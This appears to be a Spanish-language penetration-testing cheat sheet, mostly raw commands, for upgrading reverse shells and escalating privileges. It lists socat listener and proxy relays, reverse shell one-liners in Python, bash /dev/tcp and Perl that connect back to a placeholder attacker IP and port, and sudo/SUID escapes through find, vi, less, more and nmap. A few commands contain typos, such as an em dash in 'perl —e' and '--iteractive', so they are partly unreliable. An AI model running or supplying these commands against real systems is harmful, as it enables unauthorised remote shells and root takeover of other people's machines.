# Reverse shells
## Shells más estables e interactivas:
**En Reverse Shell (a veces basta con únicamente este primer paso)**

```
python -c 'import pty; pty.spawn("/bin/bash")'
(Ctrl-Z)
```

**En Kali**

```
stty -a
stty raw -echo
fg
```

**En reverse shell**

```
reset
export SHELL=bash
export TERM=xterm-256color
stty rows <num> columns <cols>
alias ll='ls -lAh --color=auto'
```

## Con **SOCAT**

https://twitter.com/BreachedSec_com/status/1055774247665233920

Listen on 443
```
socat file:`tty`,raw,echo=0 tcp-listen:443
```
Reverse shell proxy server 10.10.10.1:8222:
```
socat UNIX-LISTEN:/tmp/x,reuseaddr,fork PROXY:10.10.10.1:x.x.x.x:443,proxyport=8222 &
socat exec:'bash -li',pty,stderr,setsid,sigint,sane unix:"/tmp/x"
```


## Shell Spawning:

```
python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("<[IP]>",<[PORT]>));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/bash","-i"]);'
```
-----------------------------
```
echo os.system('/bin/bash')
```
```
/bin/sh -i
```
```
exec 5<>/dev/tcp/<[IP]>/<[PORT]> cat <&5 | while read line; do $line 2>&5 >&5; done
```
-----------------------------
```
perl: exec "/bin/sh";
```
```
perl —e 'exec "/bin/sh";'
```
```
perl -e 'use Socket;$i="<[IP]>";$p=<[PORT]>;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'
```
-----------------------------



# Escalar privilegios:
## En caso de haber otorgado permisos SUID a cosas que no deberían, probar los siguientes ejemplos:
`sudo find /etc -exec sh -i \;`

-----------------------------

```
sudo vi
:shell
```

-----------------------------

```
sudo less file.txt
!bash
```

-----------------------------

```
sudo more long_file.txt
!bash
```

-----------------------------

En versiones de la 2.02 a la 5.21 de nmap:

```
nmap --iteractive
!sh
```

